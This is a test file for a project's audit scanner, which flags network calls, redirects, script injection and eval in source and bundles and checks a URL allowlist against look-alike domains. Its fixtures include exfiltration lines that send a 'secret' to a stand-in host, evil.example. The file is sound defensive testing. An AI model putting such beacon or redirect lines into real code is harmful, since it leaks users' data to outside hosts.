// The audit must be shown to FAIL. Each fixture is something a hostile or careless change could
// contain; every one must produce a finding. A clean fixture must produce none.

import { describe, expect, test } from "bun:test";
import { findUrls, scanBundle, scanSource, urlAllowed } from "../../scripts/audit-lib.ts";

const flagged = (code: string, path = "src/ui/x.ts") => scanSource(path, code).length > 0;

describe("source scan catches", () => {
  test.each([
    ["a plain fetch", 'fetch("https://evil.example/")'],
    ["an aliased fetch", "const f = fetch; f(url);"],
    ["a string-keyed fetch", 'globalThis["fetch"](url);'],
    ["a fetch hidden after a string containing /*", 'const a = "/*"; fetch(u); const b = "*/";'],
    ["a fetch after a string containing //", 'const u = "//x"; fetch(u);'],
    ["XMLHttpRequest", "new XMLHttpRequest()"],
    ["a WebSocket", 'new WebSocket("wss://x")'],
    ["a prefixed WebRTC constructor", "new webkitRTCPeerConnection({})"],
    ["WebTransport", 'new WebTransport("https://x")'],
    ["sendBeacon", 'navigator.sendBeacon("/x", data)'],
    ["navigation by location.href", 'location.href = "https://evil.example/?" + secret;'],
    ["navigation by location.assign", 'location.assign("https://evil.example/")'],
    ["bare location assignment", 'location = "https://evil.example/"'],
    ["window.open", 'window.open("https://evil.example/")'],
    ["an anchor click", 'const a = document.createElement("a"); a.href = u; a.click();'],
    ["a created script element", 'document.createElement("script")'],
    ["a created iframe", "document.createElement('iframe')"],
    ["a dynamic import", 'import("https://evil.example/x.js")'],
    ["eval", "eval(code)"],
    ["a new Image beacon", 'new Image().src = "https://evil.example/?" + secret'],
  ])("%s", (_name, code) => {
    expect(flagged(code)).toBe(true);
  });

  test("and ignores prose in comments, and allowed reads of location", () => {
    expect(flagged("// we never call fetch or location.href = x here\nconst a = 1;")).toBe(false);
    expect(flagged("/* window.open is not used */ const b = 2;")).toBe(false);
    expect(
      flagged("const hash = location.hash; history.replaceState(null, '', location.pathname);"),
    ).toBe(false);
  });

  test("allows the probe its fetch and Image, and the download helper its click, only", () => {
    expect(flagged('fetch("https://probe.invalid/"); new Image();', "src/ui/selfcheck.ts")).toBe(
      false,
    );
    expect(flagged("link.click();", "src/ui/dom.ts")).toBe(false);
    expect(flagged("link.click();", "src/ui/other.ts")).toBe(true);
    expect(flagged('fetch("https://x")', "src/ui/dom.ts")).toBe(true);
  });
});

describe("bundle scan", () => {
  test("allows exactly the probe and the download helper", () => {
    expect(scanBundle('fetch("x"); new Image(); a.click();')).toEqual([]);
  });
  test("flags a second fetch, even one smuggled in by a dependency", () => {
    expect(scanBundle('fetch("x"); fetch("y"); new Image();').length).toBeGreaterThan(0);
  });
  test("is not fooled by a /* string, and not tripped by a word in a giant data literal", () => {
    expect(scanBundle('var a = "/*"; fetch(u); fetch(v); var b = "*/";').length).toBeGreaterThan(0);
    const data = `"${"fetch\\n".repeat(2000)}"`;
    expect(scanBundle(`var words = ${data};`)).toEqual([]);
  });
});

describe("URL allowlist", () => {
  test("accepts the project's own URLs and paths under them", () => {
    for (const url of [
      "https://crypt.owg.me/",
      "https://crypt.owg.me/#ABC",
      "https://github.com/jclement/glasshouse",
      "https://github.com/jclement/glasshouse.git",
      "https://github.com/jclement/glasshouse/releases",
    ]) {
      expect(urlAllowed(url)).toBe(true);
    }
  });
  test("rejects look-alikes and other schemes", () => {
    for (const url of [
      "https://github.com/jclement/glasshouse-evil/x",
      "https://github.com/jclement/glasshouse.evil.example/",
      "https://crypt.owg.me.evil.example/",
      "https://evil.example/",
      "wss://crypt.owg.me/",
    ]) {
      expect(urlAllowed(url)).toBe(false);
    }
  });
  test("finds schemes of any kind and protocol-relative hosts in strings", () => {
    expect(findUrls('x = "wss://evil.example/p"')).toContain("wss://evil.example/p");
    expect(findUrls('x = "//evil.example/p"').join(" ")).toContain("//evil.example/p");
    expect(findUrls("plain text, no urls").length).toBe(0);
  });
});
